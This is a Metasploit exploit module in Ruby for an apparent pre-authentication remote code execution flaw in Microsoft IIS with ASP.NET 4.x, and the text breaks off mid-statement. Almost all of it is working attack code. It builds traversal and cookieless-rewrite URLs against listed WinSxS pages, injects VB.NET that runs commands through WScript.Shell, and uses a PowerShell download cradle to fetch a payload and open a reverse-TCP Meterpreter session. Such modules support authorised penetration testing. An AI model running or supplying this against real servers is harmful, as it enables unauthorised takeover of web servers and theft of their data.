##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Exploit::Remote
  Rank = GreatRanking

  include Msf::Exploit::Remote::HttpClient
  include Msf::Exploit::Remote::HttpServer
  include Msf::Exploit::Powershell

  # U+201C / U+201D are string delimiters to vbc and U+2028 is a line terminator; ASCII '"' cannot be part
  # of a path. Written with \u escapes so this file stays ASCII.
  QUOTE_OPEN  = "\u201C"
  QUOTE_CLOSE = "\u201D"
  LINE_SEP    = "\u2028"

  SENTINEL       = '@NEM@'   # starts every response produced by the injected code
  COMMAND_HEADER = 'X-C'     # request header the injected code reads the command line from
  CHECK_OPERANDS = [104729, 7919] # the check prints the first Mod the second ('*' and '+' cannot be in a path)
  CHECK_RESULT   = (CHECK_OPERANDS[0] % CHECK_OPERANDS[1]).to_s # "1782"
  ALIAS_MAX_CHARS   = 255    # one path segment
  QUERY_PAD_CHARS   = 400    # the query must outlast the stale path length or the worker process faults
  MAX_URL_SEGMENTS  = 32     # IIS serverRuntime/maxUrlSegments default; more gives 404.20
  MAX_UP_LEVELS     = 12     # "..." segments used when the segment budget allows; extra ones are harmless
  DEFAULT_TIMEOUT   = 90.0
  # A successful session-mode launch produces no HTTP response (see primer), so candidate
  # probes are bounded by this instead of RequestTimeout; the target fetches the payload
  # within about a second, so this only limits the wait on targets that never execute.
  PROBE_TIMEOUT     = 8.0
  # After the target fetched the stage, wait this long for the handler's callback before
  # failing the run. The session is normally already up when primer returns (fetch and
  # callback both happen inside the probe timeout that ends primer), so this only bounds
  # slow callbacks (AV scanning the stager, a cold worker process, ...).
  SESSION_WAIT      = 20.0

  SXS      = 'Windows/WinSxS/'
  WEBADMIN = '.NET Web Site Administration Tool (store copy)'
  RDWEB    = 'RD Web Access component, role not installed'
  PSWA     = 'PowerShell Web Access resources (en-us media)'
  ESSENTIALS = 'Essentials client deployment site (store copy)'

  # A component-store directory name holds the component version and a hash of the component identity, so it
  # is the same on every host at that component version and different on every other build. Within one build,
  # OS-base components (tsportalwebpart, clientdeployment, PSWA resources) are stable; netfx4-* directories
  # follow whichever .NET update a host got, so they are listed after them. Formats seen: DCS\x01 (2016, 2022)
  # and DCN\x01 (2012 R2); both read as a directive-less VB page. 12-byte DCH\x01 stubs left by servicing
  # are not listed. Windows 10/11 hold compressed copies on some hosts only; where they do not, use an
  # application page or a precompilation marker file with TARGETFILES.
  STOCK_TARGETS = [
    # Windows Server 2022 (20348): 6 hosts scanned
    [20348, 'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f/error.aspx', WEBADMIN, 'exec; seen 6/6'],
    [20348, 'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f/default.aspx', WEBADMIN, 'seen 6/6'],
    [20348, 'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515/error.aspx', WEBADMIN + ' (x86)', 'seen 20/20 org-wide'],
    [20348, 'amd64_tsportalwebfeed_31bf3856ad364e35_10.0.20348.5866_none_df1da25020777741/WebFeed.aspx', RDWEB + ' (plain comment-only page)', 'seen 6/6'],
    [20348, 'amd64_tsportalwebfeed_31bf3856ad364e35_10.0.20348.2849_none_df1b57b220799a01/WebFeed.aspx', RDWEB + ' (plain comment-only page)', 'seen 6/6'],
    [20348, 'amd64_tsportalwebpart_31bf3856ad364e35_10.0.20348.1_none_be04efa9b8a1c1d2/Default.aspx', RDWEB, 'exec (lab .405); seen 0/6, removed by servicing'],
    # Windows Server 2016 (14393): 4 hosts scanned
    [14393, 'amd64_tsportalwebpart_31bf3856ad364e35_10.0.14393.4169_none_aa5808974a2aac6c/Default.aspx', RDWEB, 'exec (field-tested 2026-12-09); seen 4/4'],
    [14393, 'amd64_clientdeployment-connectsite_31bf3856ad364e35_10.0.14393.0_none_d2443e4100c72a7c/Default.aspx', ESSENTIALS, 'exec (field-tested 2026-12-09); seen 4/4'],
    [14393, 'amd64_tsportalwebfeed_31bf3856ad364e35_10.0.14393.4046_none_aca4a72b48a4220f/WebFeed.aspx', RDWEB + ' (plain comment-only page)', 'exec (field-tested 2026-12-09); seen 4/4'],
    [14393, 'amd64_tsportalwebfeed_31bf3856ad364e35_10.0.14393.0_none_644de88504cde0e5/WebFeed.aspx', RDWEB + ' (plain comment-only page)', 'seen 4/4'],
    [14393, 'msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.14393.0_en-us_67a5643b8f3f85d7/logon.aspx', PSWA, 'exec (field-tested 2026-12-09); seen 4/4'],
    [14393, 'amd64_tsportalwebpart_31bf3856ad364e35_10.0.14393.0_none_620a5da1064dcfc0/Default.aspx', RDWEB, 'seen 3/4 (name computed earlier, now observed)'],
    [14393, 'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5/error.aspx', WEBADMIN + ', .NET 4.8', 'seen 2/4'],
    [14393, 'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb/error.aspx', WEBADMIN + ', .NET 4.8 (x86)', 'seen 2/4'],
    [14393, 'amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808/error.aspx', WEBADMIN + ', .NET 2.0/3.5', 'seen 2/4'],
    [14393, 'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08/error.aspx', WEBADMIN + ', .NET 4.8 update (x86)', 'seen 1/4'],
    [14393, 'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c/error.aspx', WEBADMIN + ', in-box 4.6.2', 'seen 1/4 (stub on 3)'],
    # Windows Server 2012 R2 (9600): 5 hosts scanned
    [9600, 'amd64_tsportalwebpart_31bf3856ad364e35_6.3.9600.16384_none_25545230c39231cd/Default.aspx', RDWEB, 'seen 5/5'],
    [9600, 'amd64_tsportalwebpart_31bf3856ad364e35_6.3.9600.19599_none_254e432ac39613a2/Default.aspx', RDWEB, 'seen 5/5'],
    [9600, 'amd64_clientdeployment-connectsite_31bf3856ad364e35_6.3.9600.16384_none_958e32d0be0b8c89/Default.aspx', ESSENTIALS, 'seen 5/5'],
    [9600, 'amd64_ram-site-accountpage_31bf3856ad364e35_6.3.9600.16384_none_be2fc30a9a4fef1e/Logon.aspx', 'Essentials Remote Web Access (store copy)', 'seen 5/5'],
    [9600, 'msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_6.3.9600.17031_en-us_2b224b0f4c5e3256/logon.aspx', PSWA, 'seen 5/5'],
    [9600, 'msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_6.3.9600.16384_en-us_2aef58cb4c83e7e4/logon.aspx', PSWA, 'seen 5/5'],
    [9600, 'amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_b33ab571f4144d23/error.aspx', WEBADMIN + ', .NET 2.0/3.5', 'seen 3/5'],
    [9600, 'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397/error.aspx', WEBADMIN + ', .NET 4.x', 'seen 3/5 (stub on 1)'],
    [9600, 'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d/error.aspx', WEBADMIN + ', .NET 4.x (x86)', 'seen 3/5'],
    [9600, 'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a/error.aspx', WEBADMIN + ', .NET 4.x', 'seen 1/5'],
    [9600, 'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3/error.aspx', WEBADMIN + ', .NET 4.x (x86)', 'seen 1/5'],
    # Windows 11 24H2/25H2 (26100/26200, also Server 2025 per the write-up): .NET 4.8.1 store copies are
    # compressed on some hosts and plain on others. x86 default.aspx is the discoverers' published target.
    [26200, 'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b/default.aspx', WEBADMIN + ', .NET 4.8.1 (x86)', 'exec (write-up); seen 39/54'],
    [26200, 'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75/error.aspx', WEBADMIN + ', .NET 4.8.1', 'seen 39/54'],
    [26200, 'amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.26100.1_none_3c6d2502e391e75a/error.aspx', WEBADMIN + ', .NET 3.5', 'seen 2/54'],
    [26100, 'amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.26100.1_none_3c6d2502e391e75a/error.aspx', WEBADMIN + ', .NET 3.5', 'seen 22/116'],
    [26100, 'x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.26100.1_none_841a5bd9f80e1060/error.aspx', WEBADMIN + ', .NET 3.5 (x86)', 'seen 22/116'],
    [26100, 'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b/default.aspx', WEBADMIN + ', .NET 4.8.1 (x86)', 'exec (write-up); seen 16/116'],
    [26100, 'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75/error.aspx', WEBADMIN + ', .NET 4.8.1', 'seen 16/116'],
    # Windows 10 20H2-22H2 (19042-19045): .NET 4.8 store copies, compressed on some hosts (2 of 5)
    [19045, 'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_a7c09bda03ee02b8/error.aspx', WEBADMIN + ', .NET 4.8', 'seen 2/5 (19043-19045)'],
    [19045, 'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_ef6dd2b1186a2bbe/error.aspx', WEBADMIN + ', .NET 4.8 (x86)', 'seen 2/5 (19043-19045)'],
    # Not observed on any host: names computed for the build's base component version
    [17763, 'amd64_tsportalwebpart_31bf3856ad364e35_10.0.17763.1_none_255bdc0b47c49755/Default.aspx', RDWEB, 'computed'],
    [26100, 'amd64_tsportalwebpart_31bf3856ad364e35_10.0.26100.1_none_31899a865827c5de/Default.aspx', RDWEB + ' (Server 2025 only)', 'computed']
  ].freeze

  BUILD_ALIASES = {
    '2012r2' => 9600, '2016' => 14393, '2019' => 17763, '2022' => 20348, '2025' => 26100,
    'win10' => 19045, 'win11' => 26200, '24h2' => 26100, '25h2' => 26200
  }.freeze
  # Windows 10 builds share one .NET 4.8 store component; 26300 previews carried only plain copies.
  BUILD_EQUIVALENT = { 19041 => 19045, 19042 => 19045, 19043 => 19045, 19044 => 19045, 26300 => 26200 }.freeze
  NO_STOCK_TARGET_BUILDS = { 22000 => 'Windows 11 21H2', 22621 => 'Windows 11 22H2', 22631 => 'Windows 11 23H2' }.freeze
  # Order to try builds in when the host's build is unknown (IIS/10.0 covers 2016 to 2025).
  DEFAULT_BUILD_ORDER = [20348, 14393, 26200, 26100, 19045, 17763, 9600].freeze
  # Server header -> builds that ship that IIS version.
  IIS_VERSION_BUILDS = { '8.5' => [9600], '8.0' => [9200], '10.0' => DEFAULT_BUILD_ORDER[0..-2] }.freeze

  REQUEST_SHAPES = %w[query path].freeze

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Microsoft IIS + ASP.NET 4.x Pre-auth RCE (CVE-2026-142748 / NemesIIS)',
        'Description' => %q{
          CVE-2026-142748 ("NemesIIS") is a pre-authentication code-execution flaw in IIS +
          ASP.NET Framework 4.x that is reached through runtime page compilation. A single anonymous
          GET compiles attacker-chosen VB.NET into a page and runs it inside w3wp.exe as the
          application-pool identity. Three behaviours chain:

            1. Legacy path handling. Applications without an httpRuntime targetFramework >= 4.6.2
               treat "..." as a parent reference, and FileUtil.IsSuspiciousPhysicalPath fails open on
               "too long" paths (> 259 chars, or containing a stray ":"), so an alias such as
               /a:.../.../.../<file> maps to any file on the application's volume.
            2. Stale query pointer in the cookieless rewrite (aspnet_filter.dll + IIS). With
               /(X(A))/.../<s x n>/..?<query>, IIS moves part of the query into the path; ASP.NET then
               validates one path (Request.Path) and compiles another (Request.FilePath), defeating the
               ":" ban and the 260-char limit.
            3. Unescaped #ExternalSource file name. The physical path is written into generated VB
               unescaped. Curly quotes close the string and U+2028 ends the line, so the rest of the
               alias compiles as source. A field initializer in the alias runs when the page object is
               created, before the pipeline's ScriptModule exception.

          Any .aspx without a Language attribute compiles as VB. On a stock server the targets are
          compressed component-store copies of framework pages under C:\Windows\WinSxS (DCS/DCN), which
          ASP.NET reads as directive-less, dependency-free pages.

          This module ports the public proof of concept (universal_poc.py). It fingerprints the Windows
          build from the Server header, tries the built-in per-build stock targets (or TARGETFILES you
          supply), confirms code execution, and then launches a PowerShell payload through the injected
          WScript.Shell to return a session (default payload: x64 Meterpreter, staged; the small
          stager is served to the target's 64-bit PowerShell and the full stage follows over the
          callback channel). Set NEM_CMD to instead run a single command and print its
          output (no session).
        },
        'License' => MSF_LICENSE,
        'Author' => [
          'Searchlight Cyber (Adam Kues)', # original NemesIIS research / CVE
          'CVE-2026-142748 PoC (universal_poc.py)',
          'Metasploit module port'
        ],
        'References' => [
          ['CVE', '2026-142748'],
          ['URL', 'https://slcyber.io/research/nemesiis-writeup'],
          ['URL', 'https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748']
        ],
        'Platform' => 'win',
        'Arch' => [ARCH_X86, ARCH_X64],
        'Targets' => [
          [ 'Windows IIS + ASP.NET 4.x (Automatic)', {} ]
        ],
        'DefaultTarget' => 0,
        'Privileged' => false,
        'DisclosureDate' => '2026-12-09',
        'Stance' => Msf::Exploit::Stance::Aggressive,
        'DefaultOptions' => {
          # x64 staged (reflective-injection) Meterpreter: the served PowerShell script wraps
          # only the small stager, which calls back and then receives the full stage over the
          # established channel. The inline x64 payload would build a ~1MB script that trips
          # cmd_psh_payload's 8191-char command-line guard, and an x86 payload would crash the
          # 64-bit PowerShell that exec_in_place below runs it in.
          'PAYLOAD' => 'windows/x64/meterpreter/reverse_tcp',
          'Powershell::exec_in_place' => true
        },
        'Notes' => {
          'Stability' => UNKNOWN_STABILITY,
          'Reliability' => UNKNOWN_RELIABILITY,
          'SideEffects' => UNKNOWN_SIDE_EFFECTS # caches an App_Web_* assembly per alias+target; IIS log entries
        }
      )
    )

    register_options(
      [
        OptString.new('NEM_CMD', [false, 'Run this single command through cmd.exe and print its output instead of establishing a session. When set, the secondary payload does not run: no reverse handler is started, no delivery server is hosted, and the PAYLOAD option is not used.']),
        OptString.new('TARGETURI', [true, 'Path of the IIS application (no query/fragment)', '/']),
        OptString.new('WindowsBuild', [false, 'Windows build of the target (9600, 14393, 17763, 20348, 19045, 26100, 26200 or 2012r2/2016/2019/2022/2025/win10/win11/24h2/25h2). Guessed from the Server header when unset.']),
        OptString.new('TARGETFILES', [false, 'Newline/comma separated list of .aspx files on the target volume that compile as VB (C:\\dir\\page.aspx or dir/page.aspx). Replaces the built-in stock targets.']),
        OptEnum.new('RequestShape', [false, 'Request shape to use', 'query', REQUEST_SHAPES]),
        OptInt.new('UpLevels', [false, "Number of '...' traversal segments (default: as many as the #{MAX_URL_SEGMENTS}-segment IIS limit allows, at most #{MAX_UP_LEVELS})"]),
        OptFloat.new('RequestTimeout', [false, 'Per-request timeout in seconds (the first request compiles)', DEFAULT_TIMEOUT])
      ]
    )
  end

  # ---------------------------------------------------------------------------------------------
  # Framework integration
  # ---------------------------------------------------------------------------------------------

  # NEM_CMD mode never calls back to the attacker, but the selected payload's LHOST
  # option is still validated as required -- and the framework only fills LHOST in
  # automatically when it picks the payload itself, which a DefaultOptions PAYLOAD
  # preempts. Fill in the address the run would have used, so the mode is not blocked
  # on an option it never reads. Session mode is untouched: LHOST stays required
  # there, because the download cradle is built from it.
  def validate
    if datastore['NEM_CMD'].present? && datastore['LHOST'].blank?
      datastore['LHOST'] = begin
        Rex::Socket.source_address(datastore['RHOST'] || '50.50.50.50')
      rescue StandardError
        '0.0.0.0'
      end
    end
    super
  end

  # NEM_CMD mode never launches a payload, so report the payload handler as disabled: the
  # framework then skips starting it in setup() (keeping the mode free of a listener, and of a
  # failure when LPORT is already in use) and also skips its post-exploit wait for a session.
  def handler_enabled?
    return false if datastore['NEM_CMD'].present?
    super
  end

  # Start the payload delivery service, falling back to a free port when the configured SRVPORT
  # is already in use (common with dev servers, containers and other listeners on 8080). The
  # download cradle is built from the datastore after the service is up, so it picks the new
  # port up automatically.
  def start_service(opts = {})
    super
  rescue Rex::BindFailed => e
    fallback = free_tcp_port
    print_warning("SRVPORT #{datastore['SRVPORT']} is in use (#{e.message}); delivering the payload on port #{fallback} instead")
    datastore['SRVPORT'] = fallback.to_s
    super
  end

  def free_tcp_port
    require 'socket'
    probe = TCPServer.new('0.0.0.0', 0)
    port = probe.addr[1]
    probe.close
    port
  end

  # ---------------------------------------------------------------------------------------------
  # Request construction (faithful port of universal_poc.py)
  # ---------------------------------------------------------------------------------------------

  def build_alias(statement)
    lines = [
      "a:" + QUOTE_CLOSE + ",1)",       # "a:" marks the mapped path "too long" for the gate; the rest ends the directive
      '#If N=0', '#Const N=1',          # the alias is replayed at every pragma site: only the first one counts
      'End Sub',                        # leave __BuildControlTree
      'Dim z=G',                        # field initializer: runs in the page constructor
      'Function G',
      'Dim c=HttpContext.Current',
      statement,
      'c.Response.End',                 # outside a cancellable period: flush and complete the request
      'End Function',
      'Sub F(__ctrl As Page)',          # takes over the remainder of the original method body
      '#End If',
      "'"                               # comments out the rest of the original directive line
    ]
    alias_str = lines.join(LINE_SEP)
    if alias_str.length > ALIAS_MAX_CHARS
      raise ArgumentError, "alias segment is #{alias_str.length} chars, limit is #{ALIAS_MAX_CHARS}"
    end
    if alias_str.match?(%r{[/\\"<>|*?]})
      raise ArgumentError, 'alias contains a character that cannot be in a path segment'
    end
    alias_str
  end

  def exec_alias
    sentinel = QUOTE_OPEN + SENTINEL + QUOTE_CLOSE
    shell = 'CreateObject(' + QUOTE_OPEN + 'WScript.Shell' + QUOTE_CLOSE + ')'
    header = 'c.Request.Headers(' + QUOTE_OPEN + COMMAND_HEADER + QUOTE_CLOSE + ')'
    build_alias("c.Response.Write(#{sentinel} & #{shell}.Exec(#{header}).StdOut.ReadAll)")
  end

  def check_alias
    sentinel = QUOTE_OPEN + SENTINEL + QUOTE_CLOSE
    build_alias("c.Response.Write(#{sentinel} & #{CHECK_OPERANDS[0]} Mod #{CHECK_OPERANDS[1]})")
  end

  # Percent-encode everything outside the character set the lab runs used unencoded.
  def encode_alias(alias_str)
    keep = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789._:,()=-'.bytes
    alias_str.encode('UTF-8').bytes.map { |b| keep.include?(b) ? b.chr : format('%%%02X', b) }.join
  end

  # urllib.parse.quote(seg, safe="") equivalent: keep A-Za-z0-9 and _.-~
  def py_quote(str)
    keep = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789_.-~'.bytes
    str.encode('UTF-8').bytes.map { |b| keep.include?(b) ? b.chr : format('%%%02X', b) }.join
  end

  def normalize_target(raw)
    path = raw.to_s.strip.tr('\\', '/')
    path = path[2..-1] if path.length >= 2 && path[1] == ':'
    path = path.gsub(%r{\A/+}, '').gsub(%r{/+\z}, '')
    if path.empty? || path.split('/', -1).any? { |seg| seg.empty? || seg == '.' || seg == '..' }
      raise ArgumentError, "not a usable target path: #{raw.inspect}"
    end
    path
  end

  def build_request_target(base, alias_str, target, up_levels, shape)
    return build_request_target_query(base, alias_str, target, up_levels) if shape == 'query'

    build_request_target_path(base, alias_str, target, up_levels)
  end

  # /(X(A))<base>/<alias>/...(/...)/<target>/<s x 3k>/..?\..(x k)?x
  def build_request_target_query(base, alias_str, target, up_levels)
    target_segments = target.split('/').map { |seg| py_quote(seg) }
    base_count = base.split('/').count { |seg| !seg.empty? }
    budget = MAX_URL_SEGMENTS - 2 - base_count - target_segments.length
    up_levels = [MAX_UP_LEVELS, budget].min if up_levels.nil?
    if up_levels < 1 || up_levels > budget
      raise ArgumentError, "#{target.inspect} needs more URL segments than IIS accepts (#{MAX_URL_SEGMENTS}): room for #{[budget, 0].max} '...' segments, got #{up_levels}"
    end
    segments = [encode_alias(alias_str)] + (['...'] * up_levels) + target_segments
    k = segments.length + 1
    parents = '\\..' * k
    "/(X(A))#{base}#{segments.join('/')}/#{'s' * (3 * k)}/..?#{parents}?x"
  end

  # <base>/<alias>/...(/...)/<target>/<s x n>/(S(x))/..?x/../(..)/zz&pad=PPP
  def build_request_target_path(base, alias_str, target, up_levels)
    target_segments = target.split('/').map { |seg| py_quote(seg) }
    base_count = base.split('/').count { |seg| !seg.empty? }
    budget = (MAX_URL_SEGMENTS - 3 - base_count) / 2 - 1 - target_segments.length
    up_levels = [MAX_UP_LEVELS, budget].min if up_levels.nil?
    if up_levels < 1 || up_levels > budget
      raise ArgumentError, "#{target.inspect} needs more URL segments than IIS accepts (#{MAX_URL_SEGMENTS}): room for #{[budget, 0].max} '...' segments, got #{up_levels}"
    end
    segments = [encode_alias(alias_str)] + (['...'] * up_levels) + target_segments
    tail = 'x' + ('/..' * (segments.length + 1)) + '/zz'
    query = tail + '&pad=' + ('P' * QUERY_PAD_CHARS)
    "#{base}#{segments.join('/')}/#{'s' * tail.length}/(S(x))/..?#{query}"
  end

  # ---------------------------------------------------------------------------------------------
  # Target selection
  # ---------------------------------------------------------------------------------------------

  def base_path
    p = target_uri.path.to_s
    p = '/' if p.empty?
    p = '/' + p unless p.start_with?('/')
    p += '/' unless p.end_with?('/')
    p
  end

  def parse_build(text)
    key = text.to_s.strip.downcase.delete(' ').sub('server', '')
    return BUILD_ALIASES[key] if BUILD_ALIASES.key?(key)

    begin
      number = Integer(key)
    rescue ArgumentError
      raise ArgumentError, "unknown build #{text.inspect}: give a number (9600, 14393, 17763, 20348, 26100) or one of #{BUILD_ALIASES.keys.join(', ')}"
    end
    BUILD_EQUIVALENT.fetch(number, number)
  end

  def stock_candidates(builds, only)
    # STOCK_TARGETS paths are relative to the component store; the request needs the full
    # "Windows/WinSxS/<component>/<file>" path (matches the PoC's _t() helper).
    ordered = []
    builds.each { |b| ordered += STOCK_TARGETS.select { |t| t[0] == b }.map { |t| SXS + t[1] } }
    unless only
      rest = STOCK_TARGETS.reject { |t| builds.include?(t[0]) }
      rest = rest.sort_by { |t| DEFAULT_BUILD_ORDER.index(t[0]) || 99 }
      ordered += rest.map { |t| SXS + t[1] }
    end
    ordered
  end

  def builds_from_server(server)
    return (IIS_VERSION_BUILDS[server.split('/', 2)[1].to_s.strip] || []).dup if server.to_s.start_with?('Microsoft-IIS/')

    []
  end

  def fingerprint_builds
    @builds ||= begin
      res = send_request_raw({ 'method' => 'GET', 'uri' => base_path, 'connection' => 'close' }, @timeout)
      res ? builds_from_server(res.headers['Server']) : []
    rescue StandardError
      []
    end
  end

  def candidate_targets(builds = nil)
    custom = []
    if datastore['TARGETFILES'].present?
      datastore['TARGETFILES'].split(/[\r\n,]/).each do |t|
        t = t.strip
        next if t.empty? || t.start_with?('#')

        begin
          custom << normalize_target(t)
        rescue ArgumentError => e
          print_warning(e.message)
        end
      end
    end
    return custom.uniq unless custom.empty?

    builds = if datastore['WindowsBuild'].present?
               [parse_build(datastore['WindowsBuild'])]
             else
               builds || fingerprint_builds
             end
    builds = DEFAULT_BUILD_ORDER.dup if builds.empty?
    if builds.all? { |b| NO_STOCK_TARGET_BUILDS.key?(b) }
      print_warning("#{NO_STOCK_TARGET_BUILDS[builds[0]]} holds no usable store page; set TARGETFILES to an application page")
    end
    stock_candidates(builds, false).uniq
  end

  # ---------------------------------------------------------------------------------------------
  # Exploit logic
  # ---------------------------------------------------------------------------------------------

  def status_hint(code)
    {
      400 => 'request rejected before compilation (cookieless stage not effective here, or a front end blocked it)',
      401 => 'the application path requires authentication',
      403 => 'the application path refused the request',
      404 => 'target file not on this host (wrong build/servicing?), ASP.NET not enabled, app targets 4.6.2+, or host patched',
      500 => 'target reached but the injected page did not compile or run (file not usable as a VB page with this alias, or WScript.Shell unavailable)'
    }[code] || 'unexpected response (proxy, WAF or custom error page?)'
  end

  # Send one request. Returns [ran, text_after_sentinel_or_nil, response_or_nil].
  def send_alias(alias_str, target, headers = nil)
    request_target = build_request_target(base_path, alias_str, target, @up_levels, @shape)
    opts = { 'method' => 'GET', 'uri' => request_target, 'connection' => 'close' }
    opts['headers'] = headers if headers
    res = send_request_raw(opts, @timeout)
    return [false, nil, nil] unless res

    text = res.body.to_s
    ran = (res.code == 200 && text.start_with?(SENTINEL))
    vprint_status("target #{target} -> HTTP #{res.code}, #{res.body.to_s.length} bytes, ran=#{ran}")
    [ran, ran ? text[SENTINEL.length..-1] : nil, res]
  end

  # Try candidates in order; return the output of the first that works (check output is '').
  def select_target(candidates, probe_command)
    candidates.each do |candidate|
      begin
        if probe_command.nil?
          ran, answer, res = send_alias(check_alias, candidate)
          output = (ran && answer.to_s.strip == CHECK_RESULT) ? '' : nil
        else
          ran, answer, res = send_alias(exec_alias, candidate, { COMMAND_HEADER => probe_command })
          output = ran ? answer.to_s : nil
        end
      rescue ArgumentError => e
        vprint_error("skipping target #{candidate}: #{e.message}")
        output = nil
        res = nil
      end
      if output
        @target = candidate
        return output
      end

      @last_failure = res ? "HTTP #{res.code}: #{status_hint(res.code)}" : 'no response'
    end
    nil
  end

  def cmd_wrap(command)
    # Run through cmd.exe so that built-ins work, with stderr folded into stdout.
    %(cmd.exe /s /c "( #{command} ) 2>&1")
  end

  def check
    @timeout = datastore['RequestTimeout'] || DEFAULT_TIMEOUT
    @up_levels = datastore['UpLevels']
    @shape = datastore['RequestShape'] || 'query'

    res = send_request_raw({ 'method' => 'GET', 'uri' => base_path, 'connection' => 'close' }, @timeout)
    return CheckCode::Unknown('No response from target') unless res

    server = res.headers['Server'].to_s
    unless server.start_with?('Microsoft-IIS/')
      return CheckCode::Safe("Server header is not IIS (#{server})")
    end
    @builds = builds_from_server(server)

    candidates = candidate_targets(@builds)
    if candidates.empty?
      return CheckCode::Safe('No candidate target files to try; set TARGETFILES')
    end

    candidates.each do |candidate|
      begin
        ran, answer, = send_alias(check_alias, candidate)
      rescue ArgumentError
        next
      end
      if ran && answer.to_s.strip == CHECK_RESULT
        return CheckCode::Vulnerable("Injected code executed via target #{candidate}")
      end
    end

    CheckCode::Safe("Target did not execute injected code (#{@last_failure || 'no candidate compiled'})")
  end

  def primer
    # Session mode: host a PowerShell payload and launch it through the injected WScript.Shell.
    @up_levels = datastore['UpLevels']
    @shape = datastore['RequestShape'] || 'query'
    request_timeout = datastore['RequestTimeout'] || DEFAULT_TIMEOUT
    @timeout = request_timeout

    candidates = candidate_targets
    if candidates.empty?
      fail_with(Msf::Module::Failure::NoTarget, 'No candidate target files to try; set TARGETFILES')
    end

    print_status("Trying #{candidates.length} candidate target(s) on #{full_uri}")

    # Build a download cradle that fetches and runs the served PowerShell payload.
    cradle = Rex::Powershell::PshMethods.download_and_exec_string(get_uri)
    cradle = Rex::Powershell::PshMethods.force_tls12 + cradle if datastore['SRVSSL']
    psh = generate_psh_command_line(noprofile: true, windowstyle: 'hidden', encodedcommand: encode_script(cradle))
    command = "cmd.exe /c start #{psh}"

    # Unlike NEM_CMD, the cradle's process tree outlives the request: the payload process keeps
    # the page's Exec().StdOut.ReadAll open for as long as it lives, so a successful launch
    # produces no HTTP response at all. Success is therefore signalled by on_request_uri (the
    # target fetching the payload URL); the probe response is only used to fail fast on targets
    # that reject the request, and PROBE_TIMEOUT bounds the wait on those that hang.
    @payload_delivered = false
    @timeout = [request_timeout, PROBE_TIMEOUT].min

    candidates.each do |candidate|
      ran, _answer, res = begin
        send_alias(exec_alias, candidate, { COMMAND_HEADER => command })
      rescue ArgumentError => e
        vprint_error("skipping target #{candidate}: #{e.message}")
        [false, nil, nil]
      end

      if @payload_delivered
        @target = candidate
        print_good("Payload delivered via target #{@target} (the target fetched the stage); waiting for session...")
        return
      end

      if ran
        # The command executed but the payload process never fetched; keep looking.
        @last_failure = 'the command executed but the payload was not fetched'
        next
      end

      @last_failure = res ? "HTTP #{res.code}: #{status_hint(res.code)}" : "no response within #{PROBE_TIMEOUT} seconds"
    end

    # Fail the run with the diagnostic instead of returning: no target ran the payload,
    # so there is nothing for the handler to call back with either.
    fail_with(Msf::Module::Failure::NoTarget, "No target executed the payload: #{@last_failure}")
  end

  def on_request_uri(cli, _req)
    print_status("Delivering PowerShell payload to #{cli.peerhost}")
    data = cmd_psh_payload(payload.encoded, payload_instance.arch.first)
    send_response(cli, data, 'Content-Type' => 'application/octet-stream')
    # The target's PowerShell received the stage. primer treats this as its success signal,
    # because the launching request itself never completes (see primer).
    @payload_delivered = true
  end

  def exploit
    if datastore['NEM_CMD'].present?
      run_single_command(datastore['NEM_CMD'])
      return
    end

    # Session mode: the same steps as SocketServer#exploit (start_service, then primer),
    # but without its final `service.wait`. That wait is for services that keep serving;
    # here the delivery service has a single job -- hand the stage script to the target --
    # and blocking on it would keep the job alive long after the session is already up.
    # The session arrives over the payload handler's callback channel instead, so wait
    # for it here: the driver's own post-exploit wait is only a couple of seconds
    # (WfsDelay), and job cleanup stops the handler once exploit() returns, which would
    # drop a callback still in flight.
    start_service
    print_status('Server started.')

    primer # fail_with if nothing ran; returns once the target fetched the stage

    session = payload_instance.wait_for_session(SESSION_WAIT)
    if session.nil?
      fail_with(Msf::Module::Failure::PayloadFailed,
